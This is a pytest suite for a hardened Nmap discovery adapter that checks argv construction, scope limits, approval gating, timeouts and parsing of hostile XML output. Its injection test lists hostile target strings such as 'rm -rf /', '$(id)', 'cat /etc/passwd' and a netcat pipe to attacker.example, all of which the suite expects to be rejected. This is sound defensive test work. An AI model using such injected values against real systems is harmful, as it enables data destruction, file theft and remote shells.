"""Issue #15 — safe Nmap discovery adapter.

Covers: exact argv construction (injection structurally impossible), target
containment and profile gating, timeouts, cancellation, process-group
cleanup, tool-version and evidence recording, and defensive parsing of
malformed/hostile output. Everything runs against a stub binary so the suite
is deterministic with or without nmap installed.
"""

import hashlib
import os
import time

import pytest

from tools.nmap_adapter import EVIDENCE_PLACEHOLDER, NmapAdapter
from tools.results import RESULT_SCHEMA_VERSION, validate_result_dict
from tools_stubs import (
    DOCTYPE_XML,
    ENTITY_BOMB_XML,
    GARBAGE_XML,
    GOOD_XML,
    SCOPE_NETWORKS,
    TRUNCATED_XML,
    WRONG_ROOT_XML,
    make_stub_tool,
    write_fixture,
)

SCOPE = SCOPE_NETWORKS


@pytest.fixture()
def stub(tmp_path):
    return make_stub_tool(tmp_path)


@pytest.fixture()
def adapter(stub, tmp_path, monkeypatch):
    """Adapter bound to the stub with canned good XML."""
    monkeypatch.setenv("FAKE_NMAP_XML", str(write_fixture(tmp_path, "good.xml", GOOD_XML)))
    monkeypatch.delenv("FAKE_DELAY", raising=False)
    monkeypatch.delenv("FAKE_DELAY_TARGETS", raising=False)
    monkeypatch.setenv("FAKE_EXIT_CODE", "0")
    return NmapAdapter(binary_path=str(stub))


# --------------------------------------------------------------------------- #
# Input validation / injection resistance
# --------------------------------------------------------------------------- #
def test_argv_is_template_plus_targets_only(adapter):
    preview, errs = adapter.validate_request(
        ["192.0.2.10"], "discovery.ping", scope_networks=SCOPE
    )
    assert errs == []
    template = ["-sn", "-PE", "-PP", "-PS21,22,80,443,3389"]
    assert preview == template + ["-oX", EVIDENCE_PLACEHOLDER, "192.0.2.10/32"]


@pytest.mark.parametrize(
    "bad",
    [
        "192.0.2.1; rm -rf /",
        "192.0.2.1 -oG /tmp/pwn",
        "$(id)",
        "`id`",
        "192.0.2.1 && cat /etc/passwd",
        "192.0.2.1 | nc attacker.example 4444",
        "--script=http-shell.nse",
        "-sS",
        "lab-device.example",
        "192.0.2.1\n192.0.2.2",
        "192.0.2.1,192.0.2.2",
        "1;2",
        "192.0.2.1/../../etc",
        "",
        "  ",
        None,
        42,
        ["192.0.2.1"],
    ],
)
def test_hostile_targets_never_reach_argv(adapter, bad):
    preview, errs = adapter.validate_request(
        [bad], "discovery.ping", scope_networks=SCOPE
    )
    assert preview is None and errs


def test_unknown_profile_rejected(adapter):
    preview, errs = adapter.validate_request(
        ["192.0.2.10"], "discovery.golf", scope_networks=SCOPE
    )
    assert preview is None
    assert any("unknown profile" in e for e in errs)


def test_targets_must_be_contained_in_scope(adapter):
    preview, errs = adapter.validate_request(
        ["203.0.113.9"], "discovery.ping", scope_networks=SCOPE
    )
    assert preview is None
    assert any("outside the approved scope" in e for e in errs)


def test_targets_normalised_to_canonical_networks(adapter):
    preview, errs = adapter.validate_request(
        ["192.0.2.77"], "discovery.ping", scope_networks=SCOPE
    )
    assert errs == [] and preview[-1] == "192.0.2.77/32"


def test_max_targets_enforced(adapter):
    # 257 valid addresses inside an approved /8 — one over the 256 cap
    scope = ["10.0.0.0/8"]
    targets = [f"10.0.{i // 250}.{(i % 250) + 1}" for i in range(257)]
    preview, errs = adapter.validate_request(
        targets, "discovery.ping", scope_networks=scope
    )
    assert preview is None
    assert any("exceed the limit" in e for e in errs)


def test_scope_category_gate(adapter):
    preview, errs = adapter.validate_request(
        ["192.0.2.10"], "discovery.ping",
        scope_networks=SCOPE, allowed_profiles=["passive"],
    )
    assert preview is None
    assert any("not allowed by the approved scope" in e for e in errs)


def test_intrusive_profile_requires_approval(adapter, monkeypatch):
    monkeypatch.delenv("FAKE_EXIT_CODE", raising=False)
    result = adapter.execute(
        ["192.0.2.10"], "discovery.syn-top100",
        scope_networks=SCOPE, approval_granted=False,
    )
    assert result.status == "failed"
    assert result.error["code"] == "not-authorized"


def test_intrusive_profile_requires_root(adapter, monkeypatch):
    if hasattr(os, "geteuid") and os.geteuid() == 0:  # pragma: no cover (CI runner)
        pytest.skip("running as root")
    result = adapter.execute(
        ["192.0.2.10"], "discovery.syn-top100",
        scope_networks=SCOPE, approval_granted=True,
    )
    assert result.status == "failed"
    assert "root privileges" in result.error["message"]


def test_intrusive_profile_authorised_path(adapter, monkeypatch):
    if hasattr(os, "geteuid") and os.geteuid() == 0:  # pragma: no cover
        pytest.skip("running as root")
    monkeypatch.setattr(os, "geteuid", lambda: 0, raising=False)
    result = adapter.execute(
        ["192.0.2.10"], "discovery.syn-top100",
        scope_networks=SCOPE, approval_granted=True,
    )
    assert result.status == "completed"
    assert result.argv[0] == "-sS"


def test_negative_deadline_rejected(adapter):
    result = adapter.execute(
        ["192.0.2.10"], "discovery.ping",
        scope_networks=SCOPE, deadline_s=-1,
    )
    assert result.status == "failed" and result.error["code"] == "invalid-input"


# --------------------------------------------------------------------------- #
# Health / version recording
# --------------------------------------------------------------------------- #
def test_tool_version_recorded_from_health_probe(adapter):
    result = adapter.execute(
        ["192.0.2.10"], "discovery.ping", scope_networks=SCOPE
    )
    assert result.status == "completed"
    assert result.tool_version and result.tool_version.startswith("7.")


def test_missing_binary_maps_to_tool_missing(tmp_path):
    adapter = NmapAdapter(binary_path=str(tmp_path / "absent"))
    result = adapter.execute(
        ["192.0.2.10"], "discovery.ping", scope_networks=SCOPE
    )
    assert result.status == "failed"
    assert result.error["code"] == "tool-missing"


# --------------------------------------------------------------------------- #
# Execution lifecycle: timeout, cancellation, cleanup, crash
# --------------------------------------------------------------------------- #
def test_timeout_enforced_and_process_killed(adapter, tmp_path, monkeypatch):
    pidfile = tmp_path / "child.pid"
    monkeypatch.setenv("FAKE_DELAY", "10")
    monkeypatch.setenv("FAKE_DELAY_TARGETS", "192.0.2.30")
    monkeypatch.setenv("FAKE_PIDFILE", str(pidfile))
    result = adapter.execute(
        ["192.0.2.30"], "discovery.ping",
        scope_networks=SCOPE, deadline_s=1.0,
    )
    assert result.status == "timeout"
    assert result.error["code"] == "timeout"
    assert result.evidence["size_bytes"] == 0
    # the stub (and its whole process group) must be gone shortly after
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline:
        if not pidfile.exists():
            time.sleep(0.05)
            continue
        break
    assert pidfile.exists(), "stub did not record its pid"
    pid = int(pidfile.read_text())
    with pytest.raises(ProcessLookupError):
        os.kill(pid, 0)


def test_cancellation_honoured(adapter, monkeypatch):
    import threading

    monkeypatch.setenv("FAKE_DELAY", "10")
    monkeypatch.setenv("FAKE_DELAY_TARGETS", "192.0.2.31")
    cancel_event = threading.Event()
    cancel_event.set()
    result = adapter.execute(
        ["192.0.2.31"], "discovery.ping",
        scope_networks=SCOPE, cancel_event=cancel_event,
    )
    assert result.status == "cancelled"
    assert result.error["code"] == "cancelled"


def test_nonzero_exit_maps_to_tool_crashed(adapter, monkeypatch):
    monkeypatch.setenv("FAKE_EXIT_CODE", "2")
    result = adapter.execute(
        ["192.0.2.10"], "discovery.ping", scope_networks=SCOPE
    )
    assert result.status == "failed"
    assert result.error["code"] == "tool-crashed"


def test_completed_run_has_evidence_digest(adapter):
    result = adapter.execute(
        ["192.0.2.10"], "discovery.ping", scope_networks=SCOPE
    )
    assert result.status == "completed"
    assert result.evidence["kind"] == "nmap-xml"
    assert result.evidence["parser"] == "nmap-xml/1"
    assert result.evidence["size_bytes"] == len(GOOD_XML)
    assert result.evidence["digest_sha256"] == hashlib.sha256(GOOD_XML).hexdigest()
    # one up host with two open ports parsed from the canned XML
    assert [h["ip"] for h in result.hosts] == ["192.0.2.10"]
    assert result.stats["hosts_up"] == 1
    ports = result.hosts[0]["ports"]
    assert [(p["port"], p["state"], p["service"]) for p in ports] == [
        (80, "open", "http"), (443, "open", "https"),
    ]
    assert result.hosts[0]["hostnames"] == ["lab-device.example"]


def test_result_payload_validates_against_schema(adapter):
    for targets in (["192.0.2.10"], ["bogus"], []):
        result = adapter.execute(targets, "discovery.ping", scope_networks=SCOPE)
        assert validate_result_dict(result.to_dict()) == []


def test_recorded_argv_hides_ephemeral_evidence_path(adapter):
    result = adapter.execute(
        ["192.0.2.10"], "discovery.ping", scope_networks=SCOPE
    )
    assert result.argv[-1] == "192.0.2.10/32"
    assert EVIDENCE_PLACEHOLDER in result.argv
    assert not any(arg.startswith("/") for arg in result.argv)


# --------------------------------------------------------------------------- #
# Hostile output handling
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    "payload,code",
    [
        (DOCTYPE_XML, "output-unsafe"),
        (ENTITY_BOMB_XML, "output-unsafe"),
        (GARBAGE_XML, "output-unparseable"),
        (WRONG_ROOT_XML, "output-unparseable"),
        (TRUNCATED_XML, "output-unparseable"),
        (b"\x89PNG\r\n\x1a\nnot-xml", "output-unparseable"),
        (b"<nmaprun>\xff\xfe</nmaprun>", "output-unparseable"),
        (b"", "output-unparseable"),
    ],
)
def test_hostile_output_never_crashes(adapter, monkeypatch, tmp_path, payload, code):
    monkeypatch.setenv("FAKE_NMAP_XML", str(write_fixture(tmp_path, "hostile.xml", payload)))
    result = adapter.execute(
        ["192.0.2.10"], "discovery.ping", scope_networks=SCOPE
    )
    assert result.status == "failed"
    assert result.error["code"] == code


def test_oversized_output_rejected(adapter, monkeypatch, tmp_path):
    big = b"<?xml version='1.0'?><nmaprun>" + b"<!-- pad -->" * 900_000 + b"</nmaprun>"
    assert len(big) > 8_388_608
    monkeypatch.setenv("FAKE_NMAP_XML", str(write_fixture(tmp_path, "big.xml", big)))
    result = adapter.execute(
        ["192.0.2.10"], "discovery.ping", scope_networks=SCOPE
    )
    assert result.status == "failed"
    assert result.error["code"] == "output-unsafe"


def test_host_count_capped(adapter):
    hosts_xml = b"".join(
        b"<host><status state='up'/><address addr='192.0.2.%d'/></host>" % (i % 254 + 1)
        for i in range(4_500)
    )
    data = b"<?xml version='1.0'?><nmaprun>" + hosts_xml + b"</nmaprun>"
    hosts, stats, err = adapter.parse_output(data)
    assert err is None
    assert len(hosts) == 4096
    assert stats["truncated"] is True


def test_parse_output_stays_bounded_on_dup_ports(adapter):
    data = (
        b"<?xml version='1.0'?><nmaprun><host><address addr='192.0.2.10'/><ports>"
        + b"<port protocol='tcp' portid='80'><state state='open'/></port>" * 2_000
        + b"</ports></host></nmaprun>"
    )
    hosts, stats, err = adapter.parse_output(data)
    assert err is None
    assert len(hosts[0]["ports"]) == 1  # duplicates collapsed, bounded at 512
